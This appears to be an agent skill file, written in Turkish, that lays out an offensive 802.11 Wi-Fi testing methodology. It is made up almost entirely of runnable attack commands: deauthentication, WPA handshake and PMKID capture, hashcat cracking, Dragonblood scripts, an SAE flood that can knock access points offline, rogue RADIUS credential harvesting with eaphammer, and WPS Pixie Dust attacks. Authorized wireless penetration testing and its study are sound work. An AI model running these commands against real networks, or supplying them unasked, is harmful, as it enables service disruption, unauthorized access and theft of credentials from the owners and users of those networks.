---
name: offensive-wifi
description: "Red team angajmanları ve kablosuz güvenlik denetimleri için 802.11 Wi-Fi saldırı ve test metodolojisi. Monitör modu kurulumu, WPA/WPA2-PSK el sıkışma (handshake) yakalama ve PMKID saldırıları, WPA3 SAE seviye düşürme ve Dragonblood açıkları, WPA-Enterprise (EAP) saldırıları (MSCHAPv2 kırma, EAP-TLS sertifika hırsızlığı, sahte RADIUS), Karma / Known Beacons / Mana sahte erişim noktaları, sahte karşılama portalı (captive portal), KRACK ve FragAttacks, WPS Pixie Dust, yetkilendirme iptali (deauth) saldırıları, sahte AP kurulumu (hostapd-mana), 802.1X atlatma, MAC rastgeleleştirmesini aşma, BLE/Zigbee/IEEE 802.15.4 yan bantları ve Wi-Fi 6/6E/7 değerlendirmelerini kapsar. Kablosuz sızma testi, çevre taraması (war-driving) veya kurumsal kablosuz ağ segmentasyonunu test ederken kullanılır."
---

# Kablosuz Ağlar / 802.11 — Güvenlik Test Metodolojisi

## Hızlı İş Akışı

1. Uygun adaptörü seçin (monitör modu + paket enjeksiyonu + hedef için doğru frekans bandı/PHY)
2. Hava sahasını pasif olarak keşfedin — topolojiyi anlamadan asla deauth göndermeyin
3. Saldırı vektörünü belirleyin: el sıkışma yakalama, PMKID, sahte ikiz (evil twin), KARMA veya WPS
4. Çevrimdışı (offline) parola kırma yöntemini kullanın; çevrimiçi kaba kuvvet saldırılarına bel bağlamayın
5. WPA-Enterprise söz konusuysa, ele geçirilen kimlik bilgileri veya sahte RADIUS üzerinden iç ağa sıçrayın

---

## Donanım ve Adaptör Seçimi

| Yonga Seti (Chipset) | Güçlü Yönleri | Notlar |
|---|---|---|
| Atheros AR9271 (Alfa AWUS036NHA) | Güçlü 2.4 GHz monitör modu + enjeksiyon | Yalnızca 802.11n |
| Realtek RTL8812AU (AWUS036ACH) | Çift bant (dual-band), enjeksiyon | Sürücü: `aircrack-ng/rtl8812au` |
| MediaTek MT7612U (AWUS036ACM) | Kararlı çift bant | Modern Linux çekirdeklerinde yerel destek |
| MediaTek MT7921AU | Wi-Fi 6 monitör modu (sınırlı) | Yamalı sürücü gerektirir |
| AWUS036AXML / AXM | Wi-Fi 6E (6 GHz) | Çok yeni — sürücü durumunu kontrol edin |

```bash
# Monitör modu ve paket enjeksiyonunu doğrulama
sudo airmon-ng check kill
sudo airmon-ng start wlan0
sudo aireplay-ng --test wlan0mon
iw list | grep -A 8 "Supported interface modes"
```

---

## Keşif (Reconnaissance)

```bash
# Çok kanallı ve tüm bantlarda pasif keşif
sudo airodump-ng wlan0mon --band abg

# Belirli bir kanal ve BSSID hedefleme
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w cap wlan0mon

# Gizli SSID tespiti — istemci probunu bekle veya kontrollü deauth gönder
sudo airodump-ng -c 6 --essid-regex "." wlan0mon

# Çevre keşfi (war-driving) için Kismet
kismet -c wlan0mon
```

**Kaydedilmesi gereken kritik veriler:** BSSID, ESSID, kanal, şifreleme türü, PMF durumu, istemci listesi, RSSI (sinyal gücü), üretici OUI.

---

## WPA / WPA2-PSK

### Dört Yönlü El Sıkışma (4-Way Handshake) Yakalama

```bash
# Hedefli yakalama
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w handshake wlan0mon

# Yeniden bağlanmaya zorlama (tüm AP'yi değil, tek bir istemciyi deauth edin)
sudo aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon
```

EAPOL çerçevelerinin geçerliliğini doğrulayın:

```bash
hcxpcapngtool -o hash.hc22000 handshake-01.cap
```

### PMKID (İstemciye İhtiyaç Duymayan Yöntem)

PMKID, AP'den istasyona gönderilen ilk mesajda yer alır — ağa hiçbir istemci bağlı olmasa bile elde edilebilir.

```bash
sudo hcxdumptool -i wlan0mon -o pmkid.pcapng \
  --enable_status=1 --filterlist_ap=targets.txt --filtermode=2

hcxpcapngtool -o hash.hc22000 pmkid.pcapng
```

### Çevrimdışı Parola Kırma (Cracking)

```bash
# GPU sözlük saldırısı
hashcat -m 22000 hash.hc22000 wordlist.txt -r rules/OneRuleToRuleThemAll.rule

# Maske saldırısı (örneğin operatör varsayılanı 10 haneli rakamlar)
hashcat -m 22000 hash.hc22000 -a 3 ?d?d?d?d?d?d?d?d?d?d

# Bilinen modem/operatör algoritma anahtarları (UPC, Sky, BTHub üreticileri)
upc_keys ESSID | hashcat -m 22000 hash.hc22000 -
```

---

## WPA3 / SAE

### Geçiş Modunu Düşürme (Transition-Mode Downgrade)

AP hem WPA2 hem de WPA3 destekliyorsa (geçiş modu), yalnızca RSN yayınlayan sahte bir beacon göndererek istemcileri WPA2'ye zorlayabilir ve PSK olarak el sıkışmayı yakalayabilirsiniz.

### Dragonblood (CVE-2019-9494/9495/13377)

SAE üzerindeki yan kanal ve seviye düşürme zafiyetleri. Yetersiz eğri çeşitliliğine sahip eski hostapd sürümleri (<2.10), zamanlama ve önbellek saldırılarıyla parola parçalarını sızdırır.

```bash
# Referans uygulama
git clone https://github.com/vanhoefm/dragonblood
python3 dragondrain.py wlan0mon AA:BB:CC:DD:EE:FF
python3 dragontime.py --bssid AA:BB:CC:DD:EE:FF --iface wlan0mon
```

### SAE Kimlik Doğrulama Taşması (Kaynak Tüketimi)

```bash
sudo mdk4 wlan0mon a -a AA:BB:CC:DD:EE:FF -m -s 1024
# AP işlemcisinde yoğun kriptografik hesaplama tetikler; düşük donanımlı AP'leri DoS'a uğratabilir
```

---

## WPA-Enterprise (802.1X / EAP)

### Yöntem Tespiti

```bash
# Yöntemi parmak iziyle belirlemek için ilk EAP-Request/Identity paketini izleyin
tshark -i wlan0mon -Y "eapol || eap" -V
```

| İç EAP Yöntemi | Saldırı Yöntemi |
|---|---|
| EAP-MSCHAPv2 (PEAP/TTLS) | NetNTLMv1 benzeri sorguyu (challenge) çevrimdışı kırma |
| EAP-GTC | Düz metin parola — sahte RADIUS ile yakalama |
| EAP-TLS | İstemci sertifikasını çalma (kullanıcı anahtarlığı / DPAPI / NDES) |
| EAP-PWD | Dragonblood sınıfı yan kanal saldırıları |

### Sahte RADIUS Saldırısı (MSCHAPv2 / GTC)

```bash
# eaphammer — otomatik sahte AP + RADIUS sunucusu
eaphammer -i wlan0 --essid CorpWiFi --bssid AA:BB:CC:DD:EE:FF \
  --auth wpa-eap --creds

# Yakalanan özetleri asleap veya hashcat ile kırma
asleap -C challenge -R response -W wordlist.txt
```

**Kritik Güvenlik Unsuru:** Sunucu sertifikasını ve Common Name (CN) doğrulamayan istemciler savunmasızdır. `ServerValidation` kapalı olan cihazlar kimlik bilgilerini doğrudan sahte RADIUS'a teslim eder.

---

## WPS (Wi-Fi Protected Setup)

### Pixie Dust (Çevrimdışı Kırma)

```bash
# WPS değişimini yakalama
reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -K 1 -vvv
# Veya
bully -b AA:BB:CC:DD:EE:FF -d -v 3 wlan0mon
```

Savunmasız yonga setleri: Ralink, Realtek, eski Broadcom ve MediaTek. Rastgele sayılar (nonce) tahmin edilebilir olduğunda Pixiewps saniyeler içinde PIN'i çözer.

---

## Wi-Fi 6 / 6E / 7 Güvenlik Notları

- **6 GHz (Wi-Fi 6E)**: Yalnızca WPA2 modunu devre dışı bırakır; WPA3 ve PMF zorunludur.
- **OFDMA / MU-MIMO**: Klasik paket enjeksiyonu RU (Resource Unit) tahsisleriyle uyuşmayabilir — iletimi test ortamında doğrulayın.
- **MLO (Wi-Fi 7)**: Tek bir istemci aynı anda birden fazla bağlantı üzerinden veri aktarır — oturumu yakalamak için tüm bağlantı kanallarının eşzamanlı izlenmesi gerekir.

---

## Doğrulama Kontrol Listesi

```bash
# 1. Ortam kurulumu
sudo airmon-ng check kill && sudo airmon-ng start wlan0
sudo iw reg set TR

# 2. Pasif Keşif (henüz deauth yapmayın)
sudo airodump-ng wlan0mon --band abg --write recon

# 3. PMKID taraması (istemcisiz)
sudo hcxdumptool -i wlan0mon -o pmkid.pcapng --enable_status=1

# 4. PMKID yoksa hedefli el sıkışma yakalama
sudo airodump-ng -c <ch> --bssid <AP> -w cap wlan0mon &
sudo aireplay-ng --deauth 3 -a <AP> -c <client> wlan0mon

# 5. Çevrimdışı parola kırma
hashcat -m 22000 hash.hc22000 wordlist.txt -r best64.rule

# 6. Kurumsal ağ ise → eaphammer ile sahte RADIUS denetimi
```

---

## Temel Referanslar

- MITRE ATT&CK: T1200 (Donanım Eklemeleri), T1557.004 (Sahte İkiz ile Ortadaki Adam)
- IEEE 802.11-2020 Şartnamesi
- WPA3 Şartnamesi / Dragonblood: dragonblood.net
- hcxtools ve hashcat: hashcat.net
- Kaynak: https://github.com/SnailSploit/offensive-checklist/blob/main/wireless.md
